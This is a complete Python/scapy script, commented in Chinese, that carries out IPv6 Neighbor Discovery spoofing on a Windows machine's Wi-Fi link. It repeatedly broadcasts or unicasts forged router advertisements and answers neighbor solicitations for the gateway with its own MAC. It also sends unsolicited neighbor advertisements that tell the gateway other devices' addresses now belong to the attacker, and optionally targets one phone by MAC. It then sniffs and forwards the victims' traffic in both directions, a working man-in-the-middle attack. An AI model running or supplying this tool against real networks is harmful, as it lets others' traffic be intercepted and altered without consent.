#!/usr/bin/env python3
"""
IPv6 NDP 欺骗 v2（调优版）

改进:
  1. NA 只抢答网关相关（不干扰其他邻居）
  2. RA 默认不带前缀（避免破坏设备地址配置）
  3. 网关 MAC 从 NDP 表正确获取（排除全零）
  4. 双向：向网关发 NA，让回程也经过我们
  5. 统计细分：上行/下行、NS/NA/RA

用法（管理员）:
  python ndp_spoof.py 60
  python ndp_spoof.py 60 --prefix 2408:822e:1272:9597::
  python ndp_spoof.py 60 --with-prefix
"""
import os
import re
import subprocess
import sys
import threading
import time

from scapy.all import (
    Ether, IPv6, ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr, ICMPv6NDOptPrefixInfo,
    ICMPv6ND_NS, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr,
    sendp, sniff,
)
from scapy.arch.windows import get_windows_if_list

IFACE_NPF = None
MY_MAC = None
MY_LL = None
GW_LL = None
GW_MAC = None
PREFIX = None
USE_PREFIX = False

TARGET_MAC = None    # 手机 MAC（可选，用于精确判断方向）
TARGET_LL = None     # 手机链路本地地址（可选，RA 单播只发给它）

running = {"v": True}
stats = {
    "ra": 0, "na_reply": 0, "na_gw_ask": 0, "na_to_gw": 0,
    "rx_up": 0, "rx_down": 0, "fwd_up": 0, "fwd_down": 0,
    "gw_ns": 0, "pkts": [], "err": "",
}
learned = set()      # 学习到的其他设备 IPv6 地址
lock = threading.Lock()


def pick_wlan():
    for i in get_windows_if_list():
        d = i.get("description", "")
        if "WiFi" in d or "Wireless" in d:
            ips = i.get("ips", [])
            v4 = [x for x in ips if ":" not in x and not x.startswith("169.254")]
            v6 = [x for x in ips if ":" in x and x.lower().startswith("fe80")]
            if v4:
                return (f"\\Device\\NPF_{i['guid']}", d, i.get("mac", ""),
                        v4[0], v6[0].split("%")[0] if v6 else None)
    return None, None, None, None, None


def run_ps(cmd, timeout=15):
    try:
        o = subprocess.check_output(
            ["powershell", "-NoProfile", "-Command", cmd],
            timeout=timeout, stderr=subprocess.DEVNULL)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                return o.decode(enc).strip()
            except Exception:
                continue
    except Exception:
        pass
    return ""


def get_gw_ipv6():
    out = run_ps('(Get-NetRoute -DestinationPrefix "::/0" -ErrorAction SilentlyContinue | '
                 'Sort-Object RouteMetric | Select-Object -First 1).NextHop')
    for line in out.splitlines():
        line = line.strip()
        if ":" in line:
            return line.split("%")[0]
    return None


def get_gw_mac_v6(gw_ll):
    """获取网关 MAC：先精确查，再扫描 NDP 表，都排除全零"""
    if not gw_ll:
        return None
    out = run_ps('(Get-NetNeighbor -AddressFamily IPv6 -IPAddress "%s" '
                 '-ErrorAction SilentlyContinue).LinkLayerAddress' % gw_ll)
    for line in out.splitlines():
        m = re.search(r"(?:[0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", line)
        if m:
            mac = m.group(0).replace("-", ":").lower()
            if mac not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
                return mac
    # 退化：扫 NDP 表找 fe80 邻居里第一个有效 MAC
    out2 = run_ps('Get-NetNeighbor -AddressFamily IPv6 -ErrorAction SilentlyContinue | '
                  'Where-Object { $_.IPAddress -like "fe80*" -and $_.State -eq "Reachable" } | '
                  'Select-Object -First 3 | ForEach-Object { "$($_.IPAddress) $($_.LinkLayerAddress)" }')
    for line in out2.splitlines():
        parts = line.split()
        if len(parts) >= 2:
            mac = parts[-1].replace("-", ":").lower()
            if mac not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
                return mac
    return None


def get_prefix():
    out = run_ps(
        'Get-NetIPAddress -AddressFamily IPv6 -ErrorAction SilentlyContinue | '
        'Where-Object { $_.IPAddress -match "^2408:" -or $_.IPAddress -match "^2409:" } | '
        'Select-Object -First 1 -ExpandProperty IPAddress')
    for line in out.splitlines():
        line = line.strip()
        if ":" in line:
            parts = line.split(":")
            if len(parts) >= 4:
                return ":".join(parts[:4]) + "::"
    return None


def ra_loop():
    """持续发送伪造 RA
    有 TARGET_LL 时：单播只发给目标（不影响其他设备）
    无时：广播（会影响整个广播域）
    """
    while running["v"]:
        try:
            if TARGET_LL and TARGET_MAC:
                eth_dst = TARGET_MAC
                ip_dst = TARGET_LL
            else:
                eth_dst = "33:33:00:00:00:01"
                ip_dst = "ff02::1"

            pkt = Ether(src=MY_MAC, dst=eth_dst) / \
                  IPv6(src=MY_LL, dst=ip_dst, hlim=255) / \
                  ICMPv6ND_RA(chlim=64, routerlifetime=1800, prf=0, M=0, O=0) / \
                  ICMPv6NDOptSrcLLAddr(lladdr=MY_MAC)
            if USE_PREFIX and PREFIX:
                try:
                    pkt = pkt / ICMPv6NDOptPrefixInfo(
                        prefixlen=64, prefix=PREFIX, L=1, A=1,
                        validlifetime=2592000, preferredlifetime=604800)
                except Exception as e:
                    stats["err"] = "prefix: %s" % str(e)[:50]
            sendp(pkt, iface=IFACE_NPF, verbose=0)
            with lock:
                stats["ra"] += 1
        except Exception as e:
            with lock:
                stats["err"] = "RA: %s" % str(e)[:70]
        time.sleep(2.0)


def na_to_gateway():
    """主动向网关发 NA（unsolicited），声称学到的设备地址对应我们的 MAC
    格式: R=0(非路由器) S=0(主动) O=1(覆盖缓存)
    """
    while running["v"]:
        try:
            if GW_MAC and learned:
                for addr in list(learned)[:20]:
                    na = Ether(src=MY_MAC, dst=GW_MAC) / \
                         IPv6(src=addr, dst=GW_LL, hlim=255) / \
                         ICMPv6ND_NA(tgt=addr, R=0, S=0, O=1) / \
                         ICMPv6NDOptDstLLAddr(lladdr=MY_MAC)
                    sendp(na, iface=IFACE_NPF, verbose=0)
                    with lock:
                        stats["na_to_gw"] += 1
        except Exception as e:
            with lock:
                stats["err"] = "NA_gw: %s" % str(e)[:50]
        time.sleep(5.0)


def handle(pkt):
    if not running["v"]:
        return
    try:
        # ---------- NDP 抢答 ----------
        if ICMPv6ND_NS in pkt:
            ns = pkt[ICMPv6ND_NS]
            tgt = ns.tgt
            if not tgt or tgt == MY_LL:
                return

            esrc = (pkt[Ether].src or "").lower()
            is_gw = (GW_LL and tgt == GW_LL)
            is_known = tgt in learned
            # 【核心】网关在问某个设备（我们学到的）→ 抢答，这是让回程经过我们的关键
            is_gw_asking = (GW_MAC and esrc == GW_MAC and is_known)

            if not (is_gw or is_gw_asking):
                return      # 不抢答无关邻居

            # NA 格式修正: R=0(不是路由器) S=1(响应NS) O=1(覆盖缓存)
            na = Ether(src=MY_MAC, dst=pkt[Ether].src) / \
                 IPv6(src=tgt, dst=pkt[IPv6].src, hlim=255) / \
                 ICMPv6ND_NA(tgt=tgt, R=0, S=1, O=1) / \
                 ICMPv6NDOptDstLLAddr(lladdr=MY_MAC)
            sendp(na, iface=IFACE_NPF, verbose=0)
            with lock:
                stats["na_reply"] += 1
                if is_gw_asking:
                    stats["na_gw_ask"] += 1
                tag = "gw" if is_gw else ("gw-ask" if is_gw_asking else "known")
                stats["pkts"].append(("NA", tgt[:28], tag))
            return

        # ---------- IPv6 数据包 ----------
        if IPv6 not in pkt:
            return
        if (pkt[Ether].dst or "").lower() != MY_MAC:
            return

        src, dst = pkt[IPv6].src, pkt[IPv6].dst
        esrc = (pkt[Ether].src or "").lower()

        # 【方向判断】优先用「是否来自网关」判断，其次用目标 MAC
        if GW_MAC:
            is_down = (esrc == GW_MAC)
            is_up = (not is_down) and (esrc != (MY_MAC or "").lower())
        else:
            is_up = not (dst.startswith("fe80") or dst.startswith("ff"))
            is_down = not (src.startswith("fe80") or src.startswith("ff"))

        # 有 TARGET_MAC 时进一步约束：上行必须是目标发的
        if is_up and TARGET_MAC and esrc != TARGET_MAC:
            # 不是目标的包，只统计不学习
            with lock:
                stats["rx_up"] += 1
            return

        # 【关键】只学习上行源（手机），绝不学下行源（服务器）
        if is_up and not src.startswith(("fe80", "ff")):
            with lock:
                learned.add(src)

        with lock:
            if is_up:
                stats["rx_up"] += 1
            elif is_down:
                stats["rx_down"] += 1

        # 转发
        if is_up and GW_MAC:
            sendp(Ether(src=MY_MAC, dst=GW_MAC) / pkt[IPv6],
                  iface=IFACE_NPF, verbose=0)
            with lock:
                stats["fwd_up"] += 1
                if len(stats["pkts"]) < 5000:
                    stats["pkts"].append(("UP", src[:28], dst[:28]))
        elif is_down:
            # 下行：优先用指定/学习到的目标 MAC，其次查 NDP 表
            dst_mac = TARGET_MAC or lookup_ndp_mac(dst)
            if not dst_mac:
                dst_mac = lookup_mac_by_ipv4()
            if dst_mac:
                sendp(Ether(src=MY_MAC, dst=dst_mac) / pkt[IPv6],
                      iface=IFACE_NPF, verbose=0)
                with lock:
                    stats["fwd_down"] += 1
                    if len(stats["pkts"]) < 5000:
                        stats["pkts"].append(("DOWN", src[:28], dst[:28]))
            else:
                with lock:
                    stats["err"] = "下行无目的MAC"
    except Exception:
        pass


_ndp_cache = {"t": 0, "map": {}}
_arp_cache = {"t": 0, "mac": None}


def lookup_mac_by_ipv4():
    """从 IPv4 ARP 表找目标设备的 MAC（用于 IPv6 下行转发）"""
    now = time.time()
    if _arp_cache["mac"] and now - _arp_cache["t"] < 10:
        return _arp_cache["mac"]
    out = run_ps('Get-NetNeighbor -AddressFamily IPv4 -ErrorAction SilentlyContinue | '
                 'Where-Object { $_.LinkLayerAddress -ne "00-00-00-00-00-00" -and '
                 '$_.LinkLayerAddress -notmatch "^FF-" -and '
                 '$_.IPAddress -like "172.20.*" } | '
                 'ForEach-Object { "$($_.IPAddress)|$($_.LinkLayerAddress)" }')
    for line in out.splitlines():
        if "|" in line:
            ip, mac = line.split("|", 1)
            mac = mac.strip().replace("-", ":").lower()
            if mac in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00"):
                continue
            # 排除本机
            if mac == (MY_MAC or "").lower():
                continue
            _arp_cache["mac"] = mac
            _arp_cache["t"] = now
            return mac
    return None


def lookup_ndp_mac(ipv6):
    """从 NDP 表查 IPv6 对应的 MAC（带 5 秒缓存）"""
    now = time.time()
    if now - _ndp_cache["t"] > 5:
        out = run_ps('Get-NetNeighbor -AddressFamily IPv6 -ErrorAction SilentlyContinue | '
                     'Where-Object { $_.LinkLayerAddress -ne "00-00-00-00-00-00" } | '
                     'ForEach-Object { "$($_.IPAddress)|$($_.LinkLayerAddress)" }')
        m = {}
        for line in out.splitlines():
            if "|" in line:
                k, v = line.split("|", 1)
                m[k.strip().split("%")[0]] = v.strip().replace("-", ":").lower()
        _ndp_cache["map"] = m
        _ndp_cache["t"] = now
    return _ndp_cache["map"].get(ipv6)


def main():
    global IFACE_NPF, MY_MAC, MY_LL, GW_LL, GW_MAC, PREFIX, USE_PREFIX, TARGET_MAC, TARGET_LL

    dur = 60
    args = sys.argv[1:]
    i = 0
    while i < len(args):
        a = args[i]
        if a == "--with-prefix":
            USE_PREFIX = True
            i += 1
        elif a == "--prefix" and i + 1 < len(args):
            PREFIX = args[i + 1]
            USE_PREFIX = True
            i += 2
        elif a == "--target-mac" and i + 1 < len(args):
            TARGET_MAC = args[i + 1].lower().replace("-", ":")
            i += 2
        elif a == "--target-ll" and i + 1 < len(args):
            TARGET_LL = args[i + 1].strip().split("%")[0]
            i += 2
        elif a.isdigit():
            dur = int(a)
            i += 1
        else:
            i += 1

    iface, desc, mac, ipv4, ll = pick_wlan()
    if not iface:
        print("[X] 找不到 WLAN")
        return

    IFACE_NPF, MY_MAC, MY_LL = iface, mac, ll
    GW_LL = get_gw_ipv6()
    GW_MAC = get_gw_mac_v6(GW_LL)
    if not PREFIX:
        PREFIX = get_prefix()

    print("=" * 74)
    print("  IPv6 NDP 欺骗 v2")
    print("=" * 74)
    print("  网卡       %s" % desc)
    print("  本机 MAC   %s" % MY_MAC)
    print("  本机 IPv4  %s" % ipv4)
    print("  本机 LL    %s" % (MY_LL or "?"))
    print("  网关 LL    %s" % (GW_LL or "?"))
    print("  网关 MAC   %s%s" % (GW_MAC or "获取失败",
                                  "" if GW_MAC else "  <-- 回程转发会失败"))
    print("  前缀       %s%s" % (PREFIX or "无",
                                  "（启用）" if USE_PREFIX else "（不使用，仅告知网关MAC）"))
    print("=" * 74)

    if not MY_LL:
        print("[X] 无链路本地地址")
        return
    if not GW_LL:
        print("[X] 无 IPv6 默认网关")
        return
    if not GW_MAC:
        print("[!] 网关 MAC 获取失败，只能做单向（上行）转发")
        print("    解决: 让电脑先 ping 一次网关，或手动指定")

    print("  [i] RA 每 2 秒一次，持续 %d 秒" % dur)
    print("  [i] NA 只抢答网关和已学到的设备（不干扰其他邻居）")
    print()

    threading.Thread(target=ra_loop, daemon=True).start()
    threading.Thread(target=na_to_gateway, daemon=True).start()

    def sniffer():
        try:
            sniff(iface=IFACE_NPF, prn=handle, store=False,
                  filter="ip6 or icmp6", timeout=dur + 5)
        except Exception as e:
            print("  [sniff] %s" % e)

    threading.Thread(target=sniffer, daemon=True).start()

    t0 = time.time()
    while time.time() - t0 < dur:
        time.sleep(5)
        el = int(time.time() - t0)
        with lock:
            print("  [%03ds] RA=%d 网关NS=%d NA回复=%d(骗网关=%d) "
                  "上行=%d 下行=%d 转发=%d/%d%s" %
                  (el, stats["ra"], stats["gw_ns"], stats["na_reply"],
                   stats["na_gw_ask"], stats["rx_up"], stats["rx_down"],
                   stats["fwd_up"], stats["fwd_down"],
                   ("  ERR:" + stats["err"]) if stats["err"] else ""))

    running["v"] = False
    time.sleep(1)

    print()
    print("=" * 74)
    with lock:
        print("  RA 发送         %d" % stats["ra"])
        print("  NA 回复设备     %d" % stats["na_reply"])
        print("  NA 欺骗网关     %d" % stats["na_to_gw"])
        print("  上行捕获        %d" % stats["rx_up"])
        print("  下行捕获        %d" % stats["rx_down"])
        print("  上行转发        %d" % stats["fwd_up"])
        print("  下行转发        %d" % stats["fwd_down"])
        print("  学到的设备地址  %d 个" % len(learned))
        for a in list(learned)[:5]:
            print("    %s" % a)
    print("=" * 74)

    print()
    print("  [恢复] 发送 routerlifetime=0 的 RA")
    try:
        for _ in range(3):
            bye = Ether(src=MY_MAC, dst="33:33:00:00:00:01") / \
                  IPv6(src=MY_LL, dst="ff02::1", hlim=255) / \
                  ICMPv6ND_RA(chlim=64, routerlifetime=0)
            sendp(bye, iface=IFACE_NPF, verbose=0)
            time.sleep(0.3)
    except Exception:
        pass
    print("  [OK] 设备可能需要重连 WiFi 才能完全恢复")


if __name__ == "__main__":
    print("[i] 需要管理员权限，正在检查...")
    main()
